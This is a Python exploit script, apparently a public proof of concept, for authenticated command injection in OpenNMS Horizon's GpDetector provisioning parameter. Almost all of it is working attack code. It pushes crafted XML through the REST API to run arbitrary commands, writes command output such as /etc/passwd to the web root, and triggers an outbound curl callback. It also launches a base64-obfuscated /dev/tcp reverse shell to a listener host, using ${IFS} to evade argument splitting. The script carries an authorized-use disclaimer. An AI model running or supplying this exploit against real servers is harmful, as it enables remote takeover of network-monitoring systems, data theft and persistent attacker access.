#!/usr/bin/env python3
"""
opennms_gpdetector_rce.py

Authenticated command injection in OpenNMS Horizon via the provisioning
GpDetector `script` parameter (the "command injection" half of the SonarSource
OpenNMS research; the chained XSS is CVE-2023-0846).

The GpDetector builds a command string from its `script` parameter and hands it
to execRunner.exec -> Runtime.exec, which splits on spaces with no allow-list on
argv[0]. Supplying `/bin/bash -c <cmd>` therefore executes <cmd> under the
OpenNMS service account (usually `opennms`).

This tool drives the authenticated path only (it assumes you already have valid
OpenNMS credentials). It targets OpenNMS Horizon <= 31.0.3 (fixed in 31.0.4).

Authorized use only. Do not run this against systems you do not own or have
explicit written permission to test.
"""

import argparse
import base64
import random
import re
import string
import sys
import time
import uuid
import xml.sax.saxutils as sax

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")

try:
    import urllib3
    from urllib3.exceptions import InsecureRequestWarning

    urllib3.disable_warnings(InsecureRequestWarning)
except Exception:  # noqa: BLE001
    pass


BANNER = r"""
   ____                       _   ____  ____        _
  / __ \____  ___  ____  ____/ | / __ \/ __ \      / |
 | |  | / __ \/ _ \/ __ \/ __ \ |/ / / / / / /____  | |
 | |__| / /_/ /  __/ / / / /_/ / / /_/ / /_/ /____| | |
  \____/ .___/\___/_/ /_/\____/_/_____/_____/       |_|
      /_/   OpenNMS GpDetector command injection PoC
"""


def log(msg):
    print(f"[*] {msg}", flush=True)


def ok(msg):
    print(f"[+] {msg}", flush=True)


def err(msg):
    print(f"[-] {msg}", flush=True)


def xml_escape(value):
    return sax.escape(value, {'"': "&quot;"})


def ifs(cmd):
    """Replace literal spaces with ${IFS} so the Java-side space split keeps the
    command intact; bash expands ${IFS} back to whitespace inside `bash -c`."""
    return cmd.replace(" ", "${IFS}")


def build_foreign_source(fs, script, banner=None, timeout_ms=30000):
    banner_xml = ""
    if banner:
        banner_xml = (
            f'      <parameter key="banner" value="{xml_escape(banner)}"/>\n'
        )
    return f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<foreign-source xmlns="http://xmlns.opennms.org/xsd/config/foreign-source" name="{xml_escape(fs)}" date-stamp="{time.strftime('%Y-%m-%dT%H:%M:%S%z')}">
  <scan-interval>1d</scan-interval>
  <detectors>
    <detector name="DIAG-ICMP" class="org.opennms.netmgt.provision.detector.icmp.IcmpDetector"/>
    <detector name="{xml_escape(fs)}-gp" class="org.opennms.netmgt.provision.detector.generic.GpDetector">
      <parameter key="script" value="{xml_escape(script)}"/>
      <parameter key="timeout" value="{timeout_ms}"/>
{banner_xml}    </detector>
  </detectors>
</foreign-source>
"""


def build_requisition(fs, ip):
    fid = f"{fs}-{uuid.uuid4().hex[:8]}"
    return f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<model-import xmlns="http://xmlns.opennms.org/xsd/config/model-import" date-stamp="{time.strftime('%Y-%m-%dT%H:%M:%S%z')}" foreign-source="{xml_escape(fs)}">
  <node building="{xml_escape(fs)}" foreign-id="{fid}" node-label="{xml_escape(fs)}-node">
    <interface descr="{xml_escape(fs)}" ip-addr="{xml_escape(ip)}" managed="true" status="1" snmp-primary="P"/>
  </node>
</model-import>
"""


class OpenNMS:
    def __init__(self, base, user, password, host_header=None, verify=False, timeout=20):
        self.base = base.rstrip("/")
        self.auth = (user, password)
        self.timeout = timeout
        self.s = requests.Session()
        self.s.verify = verify
        if host_header:
            self.s.headers.update({"Host": host_header})
        self.s.headers.update({"Accept": "application/xml"})

    def _url(self, path):
        return f"{self.base}/rest/{path.lstrip('/')}"

    def get(self, path, **kw):
        return self.s.get(self._url(path), auth=self.auth, timeout=self.timeout, **kw)

    def post(self, path, data=None, **kw):
        return self.s.post(self._url(path), data=data, auth=self.auth, timeout=self.timeout, **kw)

    def put(self, path, **kw):
        return self.s.put(self._url(path), auth=self.auth, timeout=self.timeout, **kw)

    def delete(self, path, **kw):
        return self.s.delete(self._url(path), auth=self.auth, timeout=self.timeout, **kw)


def deploy(api, fs, ip, script, banner, timeout_ms=30000):
    fs_xml = build_foreign_source(fs, script, banner, timeout_ms)
    req_xml = build_requisition(fs, ip)

    r = api.post("foreignSources", data=fs_xml, headers={"Content-Type": "application/xml"})
    log(f"POST foreignSources/{fs} -> {r.status_code}")
    if r.status_code not in (200, 201, 204):
        err(f"foreign source rejected: {r.status_code} {r.text[:300]}")
        return False

    r = api.post("requisitions", data=req_xml, headers={"Content-Type": "application/xml"})
    log(f"POST requisitions -> {r.status_code}")
    if r.status_code not in (200, 201, 204):
        err(f"requisition rejected: {r.status_code} {r.text[:300]}")
        return False

    r = api.put(f"requisitions/{fs}/import?rescanExisting=true")
    log(f"PUT import ({fs}) -> {r.status_code}")
    return r.status_code in (200, 202, 204)


def find_node(api, fs):
    r = api.get("nodes", params={"foreignSource": fs})
    if r.status_code != 200:
        return None
    ids = re.findall(r'<node[^>]*\bid="(\d+)"', r.text)
    return ids[-1] if ids else None


def list_services(api, node_id, ip):
    r = api.get(f"nodes/{node_id}/ipinterfaces/{ip}/services")
    if r.status_code != 200:
        return []
    return re.findall(r"<name>([^<]*)</name>", r.text)


def wait_for_service(api, fs, ip, service_name, timeout=90, interval=5):
    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(interval)
        nid = find_node(api, fs)
        if not nid:
            log("node not created yet...")
            continue
        services = list_services(api, nid, ip)
        log(f"node {nid} services: {services or 'none'}")
        if service_name in services:
            return True
    return False


def cleanup(api, fs):
    for path in (
        f"requisitions/{fs}",
        f"requisitions/deployed/{fs}",
        f"foreignSources/{fs}",
        f"foreignSources/deployed/{fs}",
    ):
        try:
            r = api.delete(path)
            log(f"DELETE {path} -> {r.status_code}")
        except Exception as e:  # noqa: BLE001
            err(f"DELETE {path} failed: {e}")


def random_token(n=8):
    return "".join(random.choice(string.ascii_uppercase + string.digits) for _ in range(n))


def cmd_prove(api, args):
    token = random_token()
    fs = f"poc{token.lower()}"
    ip = args.interface
    script = f"/bin/bash -c echo${{IFS}}{token}"
    banner = f"(?s).*{token}.*"
    log(f"proving execution with token {token} (script: {script})")
    if not deploy(api, fs, ip, script, banner, args.timeout_ms):
        return 1
    found = wait_for_service(api, fs, ip, f"{fs}-gp", args.wait)
    if found:
        ok("RCE confirmed: GpDetector executed the script and the banner matched its stdout")
        result = 0
    else:
        err("service not detected; command may not have run, or scanner timing is off")
        result = 2
    if not args.keep:
        cleanup(api, fs)
    return result


def cmd_exec(api, args):
    token = random_token()
    fs = f"poc{token.lower()}"
    ip = args.interface
    remote = f"{args.webroot.rstrip('/')}/{token}.txt"
    command = f"{args.command} > {remote}"
    script = f"/bin/bash -c {ifs(command)}"
    log(f"executing: {args.command}")
    log(f"output will be written to {remote}")
    if not deploy(api, fs, ip, script, None, args.timeout_ms):
        return 1

    fetch_base = (args.fetch_base or args.base).rstrip("/")
    url = f"{fetch_base}/{token}.txt"
    log(f"waiting up to {args.wait}s, then fetching {url}")
    deadline = time.time() + args.wait
    last = None
    while time.time() < deadline:
        time.sleep(3)
        try:
            last = requests.get(url, auth=(args.user, args.password),
                                headers={"Host": args.host} if args.host else None,
                                verify=False, timeout=args.timeout)
            if last.status_code == 200 and last.text.strip():
                break
        except requests.exceptions.RequestException:
            pass

    if last is not None and last.status_code == 200 and last.text.strip():
        ok("command output:")
        print(last.text)
        result = 0
    else:
        code = last.status_code if last is not None else "n/a"
        err(f"could not read output (HTTP {code}). Try --webroot with the correct "
            f"path for this build, or use the shell/egress mode.")
        result = 2

    if not args.keep:
        cleanup(api, fs)
    return result


def cmd_egress(api, args):
    token = random_token()
    fs = f"poc{token.lower()}"
    ip = args.interface
    url = f"{args.lhost}:{args.lport}/{token}"
    script = f"/bin/bash -c curl${{IFS}}-s${{IFS}}-m${{IFS}}5${{IFS}}{url}"
    log(f"script: {script}")
    log(f"start a listener first, e.g.: python3 -m http.server {args.lport}")
    if args.pause:
        input("    listener up? press Enter to deploy... ")
    if not deploy(api, fs, ip, script, None, args.timeout_ms):
        return 1
    time.sleep(args.wait)
    log("check your listener log for the request path")
    if not args.keep:
        cleanup(api, fs)
    return 0


def cmd_shell(api, args):
    token = random_token()
    fs = f"poc{token.lower()}"
    ip = args.interface
    payload = f"bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1"
    b64 = base64.b64encode(payload.encode()).decode()
    script = f"/bin/bash -c echo${{IFS}}{b64}|base64${{IFS}}-d|setsid${{IFS}}bash"
    log(f"reverse shell -> {args.lhost}:{args.lport} (setsid + base64)")
    log(f"script: {script}")
    log(f"start your listener first, e.g.: nc -lvnp {args.lport}")
    if args.pause:
        input("    listener up? press Enter to deploy... ")
    if not deploy(api, fs, ip, script, None, args.timeout_ms):
        return 1
    log("shell may arrive after the import; keep the listener open")
    if not args.keep:
        cleanup(api, fs)
    return 0


def cmd_cleanup(api, args):
    cleanup(api, args.foreign_source)
    return 0


def main():
    print(BANNER)
    p = argparse.ArgumentParser(
        description="OpenNMS Horizon GpDetector authenticated command injection PoC",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    p.add_argument("--base", required=True, help="OpenNMS base URL, e.g. http://nms.example.com/opennms")
    p.add_argument("--user", default="admin", help="OpenNMS username")
    p.add_argument("--password", default="admin", help="OpenNMS password")
    p.add_argument("--host", default=None, help="optional HTTP Host header (vhost)")
    p.add_argument("--interface", default="127.0.0.2", help="loopback-ish IP put on the requisition node")
    p.add_argument("--timeout", type=int, default=20, help="HTTP timeout (seconds)")
    p.add_argument("--timeout-ms", type=int, default=30000, help="GpDetector timeout parameter (ms)")
    p.add_argument("--wait", type=int, default=35, help="seconds to wait for Provisiond")
    p.add_argument("--keep", action="store_true", help="do not delete the foreign source/requisition afterwards")
    p.add_argument("--lhost", default="127.0.0.1", help="listener host for egress/shell")
    p.add_argument("--lport", type=int, default=4444, help="listener port for egress/shell")
    p.add_argument("--no-pause", action="store_false", dest="pause",
                   help="do not wait for Enter before deploy (egress/shell)")
    p.add_argument("--webroot", default="/opt/opennms/jetty-webapps/opennms", help="filesystem dir served at <fetch-base>/")
    p.add_argument("--fetch-base", default=None, help="HTTP base used to fetch exec output (default: --base)")

    sub = p.add_subparsers(dest="mode", required=True)

    sp = sub.add_parser("prove", help="confirm RCE in-band with a banner-validated token")
    sp.set_defaults(func=cmd_prove)

    se = sub.add_parser("exec", help="run a command and read stdout via the web root")
    se.add_argument("command", help="command to execute, e.g. 'id' or 'cat /etc/passwd'")
    se.set_defaults(func=cmd_exec)

    sg = sub.add_parser("egress", help="trigger an outbound HTTP callback")
    sg.set_defaults(func=cmd_egress)

    ss = sub.add_parser("shell", help="spawn a reverse shell (base64 + setsid)")
    ss.set_defaults(func=cmd_shell)

    sc = sub.add_parser("cleanup", help="delete a leftover foreign source/requisition")
    sc.add_argument("foreign_source")
    sc.set_defaults(func=cmd_cleanup)

    args = p.parse_args()

    print()
    print("AUTHORIZED TESTING ONLY. You are responsible for having permission.")
    print()

    api = OpenNMS(args.base, args.user, args.password, args.host, verify=False, timeout=args.timeout)

    try:
        rc = args.func(api, args)
    except requests.exceptions.RequestException as e:
        err(f"request failed: {e}")
        rc = 1
    sys.exit(rc)


if __name__ == "__main__":
    main()
